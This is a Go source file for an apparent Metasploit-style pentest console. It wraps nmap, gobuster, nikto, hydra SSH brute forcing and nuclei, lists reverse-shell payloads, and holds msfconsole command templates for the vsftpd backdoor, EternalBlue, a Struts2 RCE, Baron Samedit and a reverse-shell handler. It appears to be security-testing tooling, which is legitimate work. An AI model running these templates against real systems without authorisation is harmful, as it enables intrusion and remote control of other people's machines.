package main

import (
	"fmt"
	"strings"
)

// Module is a Metasploit-style module (scanner/exploit/auxiliary/post).
type Module struct {
	Path    string // e.g. "exploit/unix/ftp/vsftpd_234_backdoor"
	Type    string // exploit | auxiliary | scanner | post
	Rank    string // manual | low | average | good | excellent
	Desc    string
	Options []Param
	Cmd     string // command template with {option}
	Check   string // optional check template
}

var (
	Modules       []Module
	currentModule *Module
)

var commonPayloads = []string{
	"cmd/unix/reverse", "cmd/unix/reverse_bash", "cmd/unix/reverse_netcat",
	"linux/x86/shell_reverse_tcp", "linux/x64/shell_reverse_tcp",
	"windows/x64/shell_reverse_tcp", "windows/x64/meterpreter/reverse_tcp",
	"python/shell_reverse_tcp", "php/meterpreter/reverse_tcp",
}

func findModule(q string) (Module, bool) {
	ql := strings.ToLower(q)
	for _, m := range Modules {
		if strings.ToLower(m.Path) == ql {
			return m, true
		}
	}
	for _, m := range Modules {
		if strings.HasSuffix(strings.ToLower(m.Path), "/"+ql) {
			return m, true
		}
	}
	return Module{}, false
}

func loadModule(m Module) {
	current = nil
	mm := m
	currentModule = &mm
	for _, p := range m.Options {
		if _, ok := vars[p.Name]; !ok && p.Default != "" {
			vars[p.Name] = p.Default
		}
	}
	info("module %s loaded. Type 'options' to review, 'run' to execute.", m.Path)
	info("docs: %s", toolDocsURL(moduleShortName(m.Path)))
	cmdOptions()
}

func moduleShortName(p string) string {
	if i := strings.LastIndexByte(p, '/'); i >= 0 {
		return p[i+1:]
	}
	return p
}

func runModule(m *Module) {
	var missing []string
	for _, p := range m.Options {
		if p.Required {
			if v, ok := vars[p.Name]; !ok || v == "" {
				missing = append(missing, p.Name)
			}
		}
	}
	if len(missing) > 0 {
		errp("missing required option(s): %s", strings.Join(missing, ", "))
		pauseHint()
		return
	}
	line := expandTemplate(m.Cmd)
	fmt.Printf("%s[ run ]%s %s\n\n", cBold+cGreen, cReset, cDim+line+cReset)
	info("docs: %s", toolDocsURL(moduleShortName(m.Path)))
	if err := runLine(line); err != nil {
		if msg := formatErr(err); msg != "" {
			errp("%s", msg)
		}
	}
}

func printPayloads() {
	fmt.Printf("%sPayloads:%s\n", cBold, cReset)
	for _, p := range commonPayloads {
		fmt.Printf("  %s\n", p)
	}
	fmt.Printf("%sSet with:%s set payload <name>\n", cDim, cReset)
}

func init() {
	Modules = []Module{
		// ---- scanners ----
		{Path: "scanner/portscan/nmap", Type: "scanner", Rank: "good", Desc: "TCP port scan",
			Options: []Param{{Name: "rhosts", Desc: "Target IP", Required: true}, {Name: "ports", Desc: "Port range", Default: "1-1000"}},
			Cmd:     "nmap -p {ports} {rhosts}"},
		{Path: "scanner/http/gobuster", Type: "scanner", Rank: "good", Desc: "Directory brute force",
			Options: []Param{{Name: "url", Desc: "Target URL", Required: true}, {Name: "wordlist", Desc: "Wordlist", Required: true}},
			Cmd:     "gobuster dir -u {url} -w {wordlist}"},
		{Path: "scanner/http/nikto", Type: "scanner", Rank: "average", Desc: "Web server scan",
			Options: []Param{{Name: "host", Desc: "Target host", Required: true}},
			Cmd:     "nikto -h {host}"},
		{Path: "scanner/ssh/brute", Type: "scanner", Rank: "average", Desc: "SSH login brute force",
			Options: []Param{{Name: "user", Desc: "User or list", Required: true}, {Name: "pass", Desc: "Pass or list", Required: true}, {Name: "target", Desc: "host", Required: true}},
			Cmd:     "hydra -l {user} -P {pass} ssh://{target}"},
		{Path: "scanner/smb/enum", Type: "scanner", Rank: "good", Desc: "SMB/NetBIOS enumeration",
			Options: []Param{{Name: "target", Desc: "Target host", Required: true}},
			Cmd:     "enum4linux -a {target}"},
		{Path: "scanner/web/log4shell", Type: "scanner", Rank: "average", Desc: "Log4Shell detection",
			Options: []Param{{Name: "url", Desc: "Target URL", Required: true}},
			Cmd:     "nuclei -u {url} -tags log4j"},
		{Path: "scanner/web/shellshock", Type: "scanner", Rank: "average", Desc: "Shellshock detection",
			Options: []Param{{Name: "url", Desc: "Target URL", Required: true}},
			Cmd:     "nuclei -u {url} -tags shellshock"},

		// ---- exploits (msfconsole) ----
		{Path: "exploit/unix/ftp/vsftpd_234_backdoor", Type: "exploit", Rank: "excellent", Desc: "vsftpd 2.3.4 backdoor",
			Options: []Param{{Name: "rhosts", Desc: "Target IP", Required: true}},
			Cmd:     `msfconsole -q -x "use exploit/unix/ftp/vsftpd_234_backdoor; set RHOSTS {rhosts}; run"`},
		{Path: "exploit/windows/smb/ms17_010_eternalblue", Type: "exploit", Rank: "excellent", Desc: "EternalBlue MS17-010",
			Options: []Param{{Name: "rhosts", Desc: "Target IP", Required: true}},
			Cmd:     `msfconsole -q -x "use exploit/windows/smb/ms17_010_eternalblue; set RHOSTS {rhosts}; run"`},
		{Path: "exploit/multi/http/struts", Type: "exploit", Rank: "good", Desc: "Struts2 OGNL RCE",
			Options: []Param{{Name: "rhosts", Desc: "Target IP", Required: true}, {Name: "targeturi", Desc: "Target URI", Default: "/"}},
			Cmd:     `msfconsole -q -x "use exploit/multi/http/struts2_content_type_ognl_rce; set RHOSTS {rhosts}; set TARGETURI {targeturi}; run"`},
		{Path: "exploit/linux/local/baron_samedit", Type: "exploit", Rank: "good", Desc: "sudo Baron Samedit LPE",
			Options: []Param{{Name: "session", Desc: "Session ID", Required: true}},
			Cmd:     `msfconsole -q -x "use exploit/linux/local/sudo_baron_samedit; set SESSION {session}; run"`},
		{Path: "exploit/multi/handler", Type: "exploit", Rank: "manual", Desc: "Payload handler",
			Options: []Param{{Name: "payload", Desc: "Payload", Required: true}, {Name: "lhost", Desc: "LHOST", Required: true}, {Name: "lport", Desc: "LPORT", Default: "4444"}},
			Cmd:     `msfconsole -q -x "use exploit/multi/handler; set PAYLOAD {payload}; set LHOST {lhost}; set LPORT {lport}; run"`},
	}
}
